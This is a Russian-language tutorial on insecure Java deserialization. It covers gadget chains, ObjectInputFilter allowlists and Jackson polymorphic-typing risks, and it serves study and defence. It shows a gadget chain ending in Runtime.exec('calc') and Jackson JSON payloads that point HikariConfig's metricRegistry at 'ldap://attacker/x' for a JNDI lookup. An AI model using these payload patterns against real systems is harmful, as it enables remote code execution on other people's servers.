# Небезопасная десериализация

## Интуиция

Когда вы разбираете JSON в `record Order(String id, BigDecimal total)`, **вы** решаете, какой
класс будет создан, и **вы** решаете, что значат его поля. Нативная Java-десериализация
устроена наоборот. Байты говорят: «создай `java.util.HashMap`, ключ которого -
`com.lib.LookupKey`, поле которого - `ChainedTransformer`...», и `ObjectInputStream` делает
ровно это, для любого `Serializable`-класса, который найдёт на classpath.

А построить объект значит выполнить код. Для каждого класса в графе поток:

1. разрешает класс, названный в потоке (`resolveClass`),
2. выделяет экземпляр **без вызова его конструктора** (вместо этого вызывается конструктор
   без аргументов первого несериализуемого суперкласса),
3. восстанавливает поля и вызывает собственный **`readObject`** класса, если он есть, затем
   `readResolve`, затем зарегистрированные проверки.

`readObject` - обычный Java-код. Он есть и у классов JDK, и чтобы сделать свою работу, им
приходится вызывать методы вложенных объектов: `HashMap.readObject` вызывает `key.hashCode()`
для каждого ключа, чтобы заново разложить бакеты, `PriorityQueue.readObject` вызывает
компаратор и так далее. **Всё это происходит внутри `ois.readObject()`, до того как вызов
вернёт управление**, и до того как ваша следующая строка сможет посмотреть на результат.

```mermaid
sequenceDiagram
    participant App as Ваш код
    participant OIS as ObjectInputStream
    participant HM as HashMap.readObject
    participant K as LookupKey (библиотека)
    participant T as Цепочка трансформеров
    App->>OIS: readObject()
    OIS->>OIS: resolveClass("java.util.HashMap")
    OIS->>HM: readObject(stream)
    HM->>K: key.hashCode()
    K->>T: factory.transform(seed)
    T->>T: Runtime.getRuntime().exec("calc")
    T-->>OIS: (команда уже выполнилась)
    OIS-->>App: HashMap
    App->>App: (Invoice) result  → ClassCastException, слишком поздно
```

## Цепочка гаджетов

Атакующий не может загрузить свой класс. Ему и не нужно. На вашем classpath уже лежат
тысячи `Serializable`-классов из JDK, Spring, Commons Collections, Groovy, Hibernate и так
далее. **Гаджет** - это такой класс, метод которого, вызванный во время десериализации,
вызывает метод одного из своих полей. Значения полей выбирает атакующий, значит, он
выбирает и то, что будет вызвано дальше. **Цепочка гаджетов** соединяет гаджеты так, что
метод, который JDK вызывает *в любом случае*, шаг за шагом ведёт к **опасному вызову
(sink)**: `Runtime.exec`, загрузке байткода, JNDI-запросу, записи файла.

Классическая простая цепочка (форма «CC6» из Commons Collections), которую примеры
воспроизводят на игрушечных классах:

| Шаг | Кто вызывает | Почему |
|---|---|---|
| `HashMap.readObject()` | `ObjectInputStream` | байты сказали «HashMap» |
| `key.hashCode()` | `HashMap.readObject` | нужно заново захешировать ключи, чтобы построить таблицу |
| `LookupKey.hashCode()` → `factory.transform(seed)` | код библиотеки | ленивый ключ кеша вычисляет значение |
| `ChainedTransformer.transform()` | `LookupKey` | передаёт результат каждого трансформера следующему |
| `ConstantTransformer` → `"java.lang.Runtime"` | цепочка | фиксированное начальное значение |
| `InvokerTransformer("getRuntime")`, затем `("exec", "calc")` | цепочка | вызывает метод **по имени** через рефлексию |

Ни одна строка кода вашего приложения здесь не участвует. Уязвимость - это *сочетание*
«мы десериализуем недоверенные байты» и «у какой-то библиотеки на нашем classpath есть
удобный гаджет». Инструменты вроде **ysoserial** содержат готовые цепочки для десятков
библиотек, а обновление Commons Collections убирает только одну цепочку.

## Почему приведение типа не помогает

```java
Invoice invoice = (Invoice) ois.readObject();   // «мы принимаем только счета»
```

Приведение выполняется **после** того, как `readObject()` построил весь граф. К этому
моменту гаджет уже отработал, и `ClassCastException` появится только в логе. То же самое
относится к проверкам `instanceof`, к Bean Validation результата и к обёртке вызова в
`try/catch`. **Любая проверка возвращённого объекта опаздывает.** Проверять нужно в
момент разрешения классов.

## ObjectInputFilter: решение до создания объекта

JEP 290 (Java 9, бэкпорт в 8u121) добавил `java.io.ObjectInputFilter`. Поток вызывает
фильтр **для каждого разрешаемого класса, каждого массива и каждой ссылки на объект, до
создания экземпляра**, и передаёт `FilterInfo` с `serialClass()`, `arrayLength()`,
`depth()`, `references()` и `streamBytes()`. Фильтр отвечает:

- `ALLOWED`: продолжать;
- `REJECTED`: поток бросает `InvalidClassException`, и ничего из этого класса не создаётся;
- `UNDECIDED`: «не мне решать». **Для фильтра потока, за которым больше ничего нет,
  UNDECIDED означает «разрешено».** Поэтому чёрный список без завершающего `!*` пропускает
  любой незнакомый класс.

```mermaid
flowchart TD
    A["поток называет класс / массив / ссылку"] --> B{"лимиты в норме? maxdepth, maxarray, maxrefs, maxbytes"}
    B -->|нет| R["REJECTED → InvalidClassException"]
    B -->|да| C{"правила шаблона слева направо: побеждает первое совпадение"}
    C -->|"совпало 'com.shop.Invoice'"| OK["ALLOWED → создать, вызвать readObject"]
    C -->|"совпало '!...' или финальный '!*'"| R
    C -->|ни одно правило не совпало| U["UNDECIDED → поток пропускает"]
```

Настройка:

```java
// per stream (most precise)
ObjectInputFilter filter = ObjectInputFilter.Config.createFilter(
        "maxdepth=10;maxarray=10000;maxbytes=65536;com.shop.Invoice;com.shop.LineItem;java.util.ArrayList;!*");
ois.setObjectInputFilter(filter);

// JVM-wide, for streams that set nothing themselves (third-party code, RMI, JMX)
//   -Djdk.serialFilter=maxdepth=10;com.shop.**;java.base/*;!*
// or the same key in $JAVA_HOME/conf/security/java.security
```

Синтаксис шаблона: `com.shop.Invoice` - один класс, `com.shop.*` - один пакет,
`com.shop.**` - пакет и его подпакеты, `java.base/*` - модуль, ведущий `!` отклоняет, а
`maxdepth=`/`maxrefs=`/`maxbytes=`/`maxarray=` задают лимиты. Для массивов сверяется тип
элемента. В Java 17 (JEP 415) появилась **фабрика фильтров**
(`ObjectInputFilter.Config.setSerialFilterFactory`, `-Djdk.serialFilterFactory`), чтобы
контекст библиотеки мог объединить свой фильтр с глобальным, а также помощники вроде
`ObjectInputFilter.allowFilter(...)`, `merge(...)` и `rejectUndecidedClass(...)`.

Правила, важные на собеседовании:

- **Белый список, в конце `!*`.** Чёрный список описывает вчерашние атаки. Когда
  `InvokerTransformer` заблокировали, Commons Collections 3 дошла до того же опасного вызова
  через `InstantiateTransformer` и `TrAXFilter`.
- **Добавляйте лимиты.** Разрешённые классы всё равно можно использовать для отказа в
  обслуживании: огромная объявленная длина массива, глубокий граф, переполняющий стек,
  вложенные `HashSet`, из-за которых `hashCode` считается экспоненциально долго.
- Белый список `java.util.*` - это не белый список. `HashMap` - точка входа классической
  цепочки.
- До JEP 290 использовали **look-ahead `ObjectInputStream`**, переопределяющий
  `resolveClass` (`ValidatingObjectInputStream` из Apache Commons IO). Идея та же, только
  без лимитов.

## Jackson: та же дыра, когда JSON называет класс

Обычный `mapper.readValue(json, Order.class)` от этого класса атак защищён. Целевой тип
задаёт ваш код, и Jackson вызывает сеттеры только тех классов, которые из него достижимы.
Дыра открывается, когда **полиморфная типизация позволяет JSON выбрать класс**:

```java
// 1. Default typing: every non-final property gets a class name in the JSON
mapper.activateDefaultTyping(LaissezFaireSubTypeValidator.instance, DefaultTyping.NON_FINAL);
//    (the older enableDefaultTyping() is deprecated for exactly this reason)
// {"details": ["com.zaxxer.hikari.HikariConfig", {"metricRegistry": "ldap://attacker/x"}]}

// 2. Per-property, by class name
@JsonTypeInfo(use = JsonTypeInfo.Id.CLASS)        // also Id.MINIMAL_CLASS
Object details;                                   // or Serializable, Comparable...
// {"details": {"@class": "com.zaxxer.hikari.HikariConfig", "metricRegistry": "ldap://..."}}
```

Тогда Jackson вызывает `Class.forName` для строки атакующего, создаёт экземпляр класса и
вызывает его **сеттеры** в порядке документа. Гаджеты здесь - сеттеры с побочными
эффектами. `JdbcRowSetImpl.setAutoCommit` подключается к `dataSourceName`, а это
JNDI-запрос. `HikariConfig.setMetricRegistry(String)` делает JNDI-запрос (CVE-2019-14540).
Другие загружают удалённый XML-контекст Spring или открывают соединение. JNDI-запрос к
LDAP-серверу атакующего - тот же примитив, который эксплуатировал Log4Shell. Новые JDK по
умолчанию больше не загружают через него удалённые классы (8u191+), но локальные
«фабричные» гаджеты всё равно превращают его в выполнение кода.

В jackson-databind есть **встроенный чёрный список** (`SubTypeValidator`) известных
классов-гаджетов. Непрерывный поток CVE в jackson-databind в 2017–2020 годах в основном
означал, что список рос ещё на один класс. Это та же гонка чёрных списков, что и выше.

Безопасные варианты, от лучшего:

```java
// a) Logical names from a closed table: the JSON never names a class
@JsonTypeInfo(use = JsonTypeInfo.Id.NAME, property = "type")
@JsonSubTypes({
    @JsonSubTypes.Type(value = CardPayment.class, name = "card"),
    @JsonSubTypes.Type(value = SbpPayment.class,  name = "sbp")})
interface Payment {}

// b) If class names are unavoidable: an allowlisting validator
PolymorphicTypeValidator ptv = BasicPolymorphicTypeValidator.builder()
        .allowIfSubType("com.shop.dto.")
        .build();
mapper.activateDefaultTyping(ptv, DefaultTyping.NON_FINAL);

// c) At least a narrow base type: the class must be a subtype of Payment
@JsonTypeInfo(use = JsonTypeInfo.Id.CLASS) Payment details;  // safe only while no gadget implements Payment
```

С `Id.NAME` строка `"com.zaxxer.hikari.HikariConfig"` - просто незнакомый идентификатор
типа. Jackson ищет его в таблице и падает, так и не превратив его в `Class`. Валидатор в
варианте (b) проверяет **имя** до загрузки класса.

То же относится к любому формату, который умеет называть типы: XStream, SnakeYAML до 2.0
(`new Yaml().load(...)` мог создать любой класс, CVE-2022-1471), `XMLDecoder`, `autoType` в
fastjson и Kryo без обязательной регистрации.

## Ответ на собеседовании за 60 секунд

> Java-десериализация позволяет *входным данным* выбирать, какие классы создавать, а
> создание выполняет код: `readObject`/`readResolve` каждого класса, плюс всё, что
> вызывают классы JDK, восстанавливая себя, например `HashMap.readObject` вызывает
> `hashCode()` у каждого ключа. Атакующий не может прислать код, но может прислать граф из
> классов, которые уже лежат на classpath, - гаджетов, связанных так, что эти вызовы ведут
> к опасному вызову вроде `Runtime.exec` или JNDI-запроса. Это цепочка гаджетов,
> классический пример - эксплойты Commons Collections. Всё выполняется внутри
> `readObject()`, поэтому приводить результат к типу уже поздно. Решение - решать *до*
> создания объекта: `ObjectInputFilter` (JEP 290), на потоке или глобально через
> `jdk.serialFilter`, в виде белого списка с `!*` в конце и с лимитами
> `maxdepth`/`maxarray`/`maxbytes`. Чёрный список блокирует только известные гаджеты. У
> Jackson та же проблема при default typing или `@JsonTypeInfo(use = CLASS)` на широком
> типе вроде `Object`: выполняются сеттеры класса, выбранного атакующим, например
> JNDI-запрос. Там решение - `Id.NAME` с `@JsonSubTypes` или белый список в
> `PolymorphicTypeValidator`. А лучше всего не принимать нативную сериализацию через
> границу доверия вовсе: JSON или Protobuf в конкретные DTO.

## Где это встречается в продакшене

- **Эндпоинты, которые принимают сериализованные объекты, не говоря об этом**: RMI и JMX,
  JMS `ObjectMessage`, старый Spring `HttpInvoker` (удалён в Spring 6), Java-сериализация в
  кешах и сессиях, объекты в cookie или скрытых полях форм, самописные бинарные протоколы.
  Ищите `AC ED 00 05` в трафике, `rO0AB` в base64 и `application/x-java-serialized-object`.
- **Волна Commons Collections в 2015 году** задела WebLogic, WebSphere, JBoss и Jenkins. Ни
  у одного из них не было ошибки в собственном коде, на classpath просто лежала библиотека с
  гаджетами.
- **Данные, которым вы доверяете, но которые писали не вы**: кеш в Redis или очередь
  сообщений, куда может писать другая команда (или атакующий, получивший к ним доступ).
  Десериализация превращает право записи в хранилище в выполнение кода на каждом читателе.
- Десериализация входит в [OWASP Top 10](topic:owasp-top-ten) («Software and Data
  Integrity Failures»). По природе она родственница [инъекций](topic:injection-attacks):
  данные, которые интерпретатор (здесь - построитель графа объектов) считает инструкциями.
  Связана она и с [mass assignment](topic:mass-assignment-data-exposure), где клиент
  выбирает, какие поля выставить, а не какие классы создать.

## Частые заблуждения и ловушки

- **«У наших классов нет `readObject`, значит, ничего не выполняется».** Он есть у классов
  JDK (`HashMap`, `PriorityQueue`, `BadAttributeValueExpException`...) и у классов
  библиотек. Классы выбирает атакующий, а не вы. Обратите внимание, что именно
  [контракт `hashCode`](topic:equals-hashcode-contract) использует
  [HashMap](topic:hashmap), когда восстанавливается.
- **«Мы проверяем тип после чтения».** Это слишком поздно, как показано выше.
- **«Мы обновили Commons Collections».** Это убирает одну цепочку. Есть и другие: для
  Spring, Groovy, Hibernate, ROME, C3P0, Click, самого JDK (`JDK7u21`) и не только.
- **«Фильтра с чёрным списком достаточно».** Нет, если только он не заканчивается на `!*`,
  но тогда это уже белый список.
- **«Конструктор проверяет инварианты».** Конструктор не вызывается. Проверяйте в
  `readObject` (с защитными копиями изменяемых полей) или используйте паттерн
  serialization proxy (`writeReplace`/`readResolve`). Исключение: **records**
  десериализуются через канонический конструктор, поэтому его проверки выполняются.
- **«Jackson безопасен, это же просто JSON».** Обычный Jackson - да. Default typing и
  идентификаторы типов в виде имён классов - нет.
- **«Нужна удалённая кодовая база, а новые JDK это блокируют».** Это касается только пути
  удалённой загрузки классов через JNDI/LDAP. Цепочкам из локальных классов сеть не нужна
  вовсе.
- **«Нас защищают `transient`-поля и `serialVersionUID`».** Они управляют совместимостью и
  тем, что пишете *вы*. Атакующий пишет свой поток.

## Заметки к практике

Лаборатория использует **настоящий** `ObjectInputStream`, настоящие вызовы `readObject`,
которые делает сам JDK, и настоящий фильтр JDK по шаблону. Классы-гаджеты - игрушки в форме
цепочки Commons Collections, а их опасные вызовы только записывают, что было бы выполнено.
Половина про Jackson - небольшая, но точная симуляция (идентификатор типа → валидатор →
проверка подтипа → встроенный чёрный список → сеттеры по порядку), потому что Jackson нет
на classpath песочницы. Попробуйте заменить шаблон фильтра в примере 4 на
`java.**;visual.**;!*` и посмотрите, как «белый список», называющий целые пакеты,
пропускает цепочку.
